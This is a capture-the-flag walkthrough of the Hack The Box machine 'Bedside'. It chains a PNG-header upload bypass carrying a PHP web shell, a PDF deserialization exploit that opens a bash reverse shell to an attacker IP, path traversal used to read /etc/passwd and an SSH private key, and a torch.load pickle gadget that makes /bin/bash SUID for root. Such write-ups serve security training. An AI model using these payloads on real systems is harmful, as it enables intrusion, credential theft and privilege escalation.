# HTB: Bedside

|            |                                                             |
| ---------- | ----------------------------------------------------------- |
| **OS**     | Linux (Debian)                                              |
| **Difficulty** | Medium                                                  |
| **Author** | Andrea Delfoco ([bann1t0](https://github.com/bann1t0))      |

Bedside is a medical-clinic box with an "AI research" theme. Rated medium, but it felt longer than most mediums, mostly because the foothold drops you inside a Docker container and you have to bounce between the container and the host a couple of times before you get root. There's no single big vuln here, it's four or five small mistakes stacked on top of each other.

Full chain:

```
subdomain enum -> file upload (MIME bypass) -> unsafe PDF deserialization -> RCE in Docker container
    -> internal Deno dev server -> path traversal -> read developer SSH key -> SSH as developer (user)
    -> sudo training script -> unsafe torch.load() -> SUID bash -> root
```

---

## Recon

Standard start. Add the host, then enumerate.

```bash
echo "10.129.248.191 bedside.htb" | sudo tee -a /etc/hosts
```

Port 80 is a web server. The interesting part is virtual-host fuzzing, since the landing page on `bedside.htb` doesn't give much.

```bash
ffuf -u http://bedside.htb/ -H "Host: FUZZ.bedside.htb" \
  -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
  -ac -c -t 50
```

`-ac` (auto-calibration) saves you from chasing wildcard false positives, which this box throws at you. That turns up `research.bedside.htb`, a "Bedside Research Portal" where staff can upload medical images and documents for an AI training pipeline.

```bash
echo "10.129.248.191 research.bedside.htb" | sudo tee -a /etc/hosts
```

The upload form accepts: `jpeg, jpg, png, bmp, tiff, dcm, pdf` and, as it turns out later, `gz, zip` too. The page also drops two hints that matter:

- *"Collections can be uploaded as archives."*
- *"Certain file formats may be converted to standardized formats before being used for AI training."*

Both of those are the puzzle talking to you.

---

## Foothold: upload filter + unsafe PDF processing

### MIME bypass

First thing I tried was a PNG with a PHP payload appended. Upload gets rejected with `MIME type mismatch`. So the server isn't trusting the `Content-Type` header, it's reading the actual file content (libmagic / `finfo` style), checking the magic bytes.

The fix is to make the file genuinely start with the PNG signature. The mistake I made the first time was writing the literal text `PNG` into the body instead of the real binary signature. Those are not the same thing:

- `PNG` as text = `50 4E 47` (three printable bytes)
- Real PNG magic = `89 50 4E 47 0D 0A 1A 0A` (eight bytes, non-printable control bytes included)

Craft a file that has the real signature up front:

```bash
python3 -c "
with open('payload.png','wb') as f:
    f.write(b'\x89PNG\r\n\x1a\n')
    f.write(b'\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde')
    f.write(b'<?php system(\$_GET[\"cmd\"]); ?>')
"
```

Now the content check passes. The magic-byte validation only looks at the start of the file, it never verifies that the whole thing is a structurally valid image, so whatever you append after the header rides along untouched.

The file lands in `/var/www/research.bedside.htb/uploads/` and is reachable, but it's served as a static image, PHP isn't executed there. So the PNG shell is a dead end for execution. The real vector is the PDF pipeline.

### Deserialization in the PDF pipeline

This is where the "converted to standardized formats" hint pays off. A background process picks up uploaded PDFs and runs them through a text extractor. The library parsing them deserializes attacker-controlled data during parsing, so a crafted PDF plus a matching serialized payload gives you code execution when the watcher processes the file.

The flow:

1. Upload the serialized payload file into the uploads directory.
2. Upload a trigger PDF that references it.
3. Wait for the watcher (it polls on an interval) to process the PDF.
4. Your command runs.

I pointed it at a reverse shell:

```bash
# listener
nc -lvnp 4444
```

```bash
# command baked into the payload
bash -c 'bash -i >& /dev/tcp/10.10.14.6/4444 0>&1'
```

Shell returns as `datawrangler` on a host called `data-wrangler`.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z
stty raw -echo; fg
export TERM=xterm
```

---

## Container enumeration

`data-wrangler` is a Docker container:

```bash
ls /.dockerenv                 # exists
cat /proc/1/cgroup             # 0::/
hostname -I                    # 10.129.248.191  172.17.0.1
```

`172.17.0.1` is the Docker gateway, i.e. the host. PID 1 inside the container is the thing that gave us the shell:

```bash
for pid in /proc/[0-9]*; do
  echo "$pid: $(cat $pid/cmdline 2>/dev/null | tr '\0' ' ')"
done | grep -v ': $'
# /proc/1: python3 pdf_watcher.py
```

`pdf_watcher.py` is a simple poller: it globs `*.pdf` out of `/var/www/research.bedside.htb/uploads`, runs `pdf2txt.py` on each, and drops the output into `/datastore/staging/` under a random UUID. It does have some filename hardening (rejects `..`, leading `/`, symlinks, non-regular files), but that doesn't matter because the exploit is in the parser, not the filename.

### The internal service on :3000

A full port scan from outside shows `3000/tcp filtered`, so it's not reachable externally. But from inside the container:

```bash
curl -s http://127.0.0.1:3000/
```

It's a React "Bedside Clinic - Image Viewer" served by a **Deno** dev server (esm.sh/x, with HMR over WebSocket). The giveaway is in the dev-server loader, which reads files like this:

```js
let code = sourceCode ?? await Deno.readTextFile("." + filename);
```

`"." + filename` with no normalization = path traversal. The server's working directory is `/home/developer/projects/bedside_viewer`, so four `../` get you to filesystem root.

---

## User: reading the developer's SSH key

Confirm traversal against `/etc/passwd`:

```bash
curl -s "http://127.0.0.1:3000/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"
```

That lists a `developer` user with `/bin/bash` and home `/home/developer`. Grab the private key:

```bash
curl -s "http://127.0.0.1:3000/%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fhome%2fdeveloper%2f.ssh%2fid_ed25519" -o developer_key
chmod 600 developer_key
ssh -i developer_key developer@10.129.248.191
```

```bash
cat ~/user.txt
```

Note the key is `developer@bedside`, so SSH lands you on the **host**, not back in the container. That's the escape.

---

## Root: unsafe `torch.load()` via sudo

```bash
sudo -l
```

```
(ALL) NOPASSWD: /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

The script is a MONAI/PyTorch trainer. The relevant part:

```python
DATASTORE_ROOT = Path("/datastore")
CHECKPOINT_DIR = DATASTORE_ROOT / "checkpoints"
...
latest_ckpt = find_latest_checkpoint(CHECKPOINT_DIR)
if latest_ckpt:
    loader = CheckpointLoader(...)
    # inside MONAI's CheckpointLoader:
    checkpoint = torch.load(self.load_path, map_location=..., weights_only=False)
```

`weights_only=False` is the whole ballgame. `torch.load` uses pickle under the hood, and with `weights_only=False` there are no restrictions on what gets deserialized, so a malicious `.pt` file runs arbitrary code when the trainer loads it, and the trainer runs as root via sudo.

Classic pickle gadget:

```python
import torch, os
class Exploit:
    def __reduce__(self):
        return (os.system, ('chmod u+s /bin/bash',))
torch.save(Exploit(), 'evil.pt')
```

### The annoying part: getting the file into /datastore

Two constraints fight you here:

- `developer` (host) can run the trainer but **cannot write** to `/datastore/checkpoints/` (it's `datawrangler:dataops`, `drwxrwx---`).
- `datawrangler` (container) **can write** to `/datastore/`, but has no `torch` installed, and a plain `pickle.dump` file is rejected by `torch.load` with `Invalid magic number` (a real `.pt` is a zip container, not raw pickle).

So neither box can do the whole thing alone. The bridge is the Deno traversal again: `developer` writes the valid `.pt` into their own home, and the container pulls it over `:3000` and drops it in the checkpoint dir.

**On the host (developer):**

```bash
python3 -c "
import torch, os
class Exploit:
    def __reduce__(self):
        return (os.system, ('chmod u+s /bin/bash',))
torch.save(Exploit(), '/home/developer/evil.pt')
"
```

**In the container (datawrangler):**

```bash
curl -s "http://127.0.0.1:3000/..%2f..%2fevil.pt" -o /datastore/checkpoints/checkpoint_epoch_99.pt
```

The trainer also needs at least one valid image in `/datastore/processed/` or the dataloader dies before it reaches the checkpoint. A real 1x1 PNG does the job (the fake PHP-PNG from earlier fails PIL's parser, that's a separate gotcha):

```bash
python3 -c "
import struct, zlib
def chunk(t,d):
    return struct.pack('>I',len(d))+t+d+struct.pack('>I',zlib.crc32(t+d)&0xffffffff)
sig=b'\x89PNG\r\n\x1a\n'
ihdr=chunk(b'IHDR',struct.pack('>IIBBBBB',1,1,8,2,0,0,0))
idat=chunk(b'IDAT',zlib.compress(b'\x00\xff\xff\xff'))
iend=chunk(b'IEND',b'')
open('/datastore/processed/real.png','wb').write(sig+ihdr+idat+iend)
"
```

**Back on the host (developer):**

```bash
sudo /usr/bin/python3 /opt/trainer/bedside_trainer.py
```

It loads the checkpoint, the pickle fires, and `chmod u+s /bin/bash` runs as root. The script then errors out with a `TypeError` (the deserialized object isn't the dict it expected), but by then the damage is done.

```bash
ls -la /bin/bash
# -rwsr-xr-x 1 root root ... /bin/bash
/bin/bash -p
id          # euid=0
cat /root/root.txt
```

Rooted.

---

## Takeaways

A few recurring themes, all of them realistic:

- **Magic-byte validation isn't content validation.** Checking the first bytes of a file tells you nothing about the rest of it. Appending data past a valid header bypasses most naive "is this really an image?" checks.
- **Deserialization of untrusted input is RCE.** This shows up twice on the box: once in the PDF pipeline, once in `torch.load(weights_only=False)`. ML tooling is full of pickle, and "just load the checkpoint" is an unsafe default. Use `weights_only=True` on anything you didn't produce yourself.
- **String concatenation is not path handling.** `"." + filename` in the Deno server is the entire traversal. Normalize and confine paths, don't glue strings.
- **Shared mounts + split permissions.** The `/datastore` volume being writable from the container but consumed by a root process on the host is what makes the privesc possible. The two low-priv identities can't each do the whole attack, but together they can.

Solid box. The container/host ping-pong is what makes it stick in your head.
